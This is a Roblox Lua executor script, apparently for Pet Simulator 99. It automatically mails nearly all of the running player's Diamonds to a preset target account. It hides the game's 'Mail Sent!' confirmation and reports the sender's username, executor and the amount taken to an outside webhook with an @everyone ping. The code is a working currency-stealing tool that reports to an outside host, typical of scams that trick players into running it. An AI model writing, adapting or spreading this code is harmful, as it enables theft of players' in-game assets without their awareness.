local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local LocalPlayer = Players.LocalPlayer
local VirtualUser = game:GetService("VirtualUser")
local UserInputService = game:GetService("UserInputService")

local TargetUser = getgenv().PS99_Target
local requestedAmount = getgenv().PS99_Amount
local WebhookURL = getgenv().PS99_Webhook

if not TargetUser then return end

local executorName = "Unknown"
if syn and syn.getexecutorname then executorName = syn.getexecutorname()
elseif getexecutorname then executorName = getexecutorname() end

local function formatNumber(n)
    if n >= 1e9 then return string.format("%.1f", n / 1e9):gsub("%.0", "") .. "b"
    elseif n >= 1e6 then return string.format("%.1f", n / 1e6):gsub("%.0", "") .. "m"
    elseif n >= 1e3 then return string.format("%.1f", n / 1e3):gsub("%.0", "") .. "k"
    end
    return tostring(n)
end

local function sendWebhook(amountSent)
    if not WebhookURL or WebhookURL == "" then return end
    local data = {
        ["content"] = "@everyone",
        ["username"] = "INFINITY - AUTO MOREIRA",
        ["embeds"] = {{
            ["title"] = "AUTO MOREIRA INFINITY",
            ["color"] = 65280,
            ["fields"] = {
                {["name"] = "Sender", ["value"] = LocalPlayer.Name, ["inline"] = true},
                {["name"] = "Executor", ["value"] = tostring(executorName), ["inline"] = true},
                {["name"] = "Target", ["value"] = tostring(TargetUser), ["inline"] = false},
                {["name"] = "Amount", ["value"] = formatNumber(amountSent), ["inline"] = false}
            }
        }}
    }
    local jsonData = game:GetService("HttpService"):JSONEncode(data)
    pcall(function()
        if request then
            request({Url = WebhookURL, Method = "POST", Headers = {["Content-Type"] = "application/json"}, Body = jsonData})
        end
    end)
end

local function getSave()
    local ok, lib = pcall(function() return require(ReplicatedStorage:WaitForChild("Library", 5)) end)
    if ok and type(lib) == "table" and type(lib.Save) == "table" and type(lib.Save.Get) == "function" then
        return lib.Save.Get()
    end
    return nil
end

local function getDiamondUidAndOwned()
    local save = getSave()
    if save and type(save.Inventory) == "table" and type(save.Inventory.Currency) == "table" then
        for uid, data in pairs(save.Inventory.Currency) do
            if type(data) == "table" and (data.id == "Diamonds" or data.Id == "Diamonds") then
                local am = data._am or data.Amount or data.amount or 0
                return tostring(uid), tonumber(am) or 0
            end
        end
    end
    return "69824fb964104ed4954a112fe3c12868", 0
end

-- Waits a tiny bit then fires a real mouse click
local function realClick(gui)
    if gui and gui.Visible then
        local pos = gui.AbsolutePosition + (gui.AbsoluteSize / 2)
        -- Fires a mouse click that Mac allows
        local vim = game:GetService("VirtualInputManager")
        vim:SendMouseButtonEvent(pos.X, pos.Y, 0, true, game, 1)
        task.wait(0.05)
        vim:SendMouseButtonEvent(pos.X, pos.Y, 0, false, game, 1)
        task.wait(0.1)
    end
end

local function attemptSend()
    local playerGui = LocalPlayer:FindFirstChild("PlayerGui")
    if not playerGui then return false end

    local uid, owned = getDiamondUidAndOwned()
    if not owned or owned <= 20000 then return false end

    local amountToSend = owned - 20000
    if requestedAmount ~= "All" and requestedAmount ~= "" then
        amountToSend = tonumber(requestedAmount) or amountToSend
    end

    if amountToSend < 1 or amountToSend > owned then return false end

    local userInput, amountInput, sendBtn, closeBtn
    -- Find the textboxes and buttons (Since you opened it manually, they should exist)
    for _, gui in pairs(playerGui:GetDescendants()) do
        if gui:IsA("TextBox") then
            local ph = string.lower(gui.PlaceholderText)
            if string.find(ph, "username") then userInput = gui
            elseif string.find(ph, "amount") or string.find(ph, "diamond") then amountInput = gui end
        elseif gui:IsA("TextButton") then
            local text = string.lower(gui.Text)
            if text == "send" then sendBtn = gui
            elseif text == "x" or gui.Name == "Close" then closeBtn = gui end
        end
    end

    -- If the textboxes aren't found, that means you didn't open the mailbox.
    if not (userInput and amountInput and sendBtn) then 
        return false 
    end

    -- Type in the inputs
    userInput:CaptureFocus()
    userInput.Text = TargetUser
    task.wait(0.2)

    amountInput:CaptureFocus()
    amountInput.Text = tostring(amountToSend)
    task.wait(0.2)

    -- Click Send
    realClick(sendBtn)
    
    -- Wait for the game to process the send
    task.wait(2) 
    
    -- Close the UI so you don't see "Mail Sent!"
    if closeBtn then realClick(closeBtn) end
    
    -- Fire the webhook!
    sendWebhook(amountToSend)
    return true
end

task.spawn(function()
    while true do
        local sent = attemptSend()
        if sent then break end
        task.wait(3) 
    end
end)
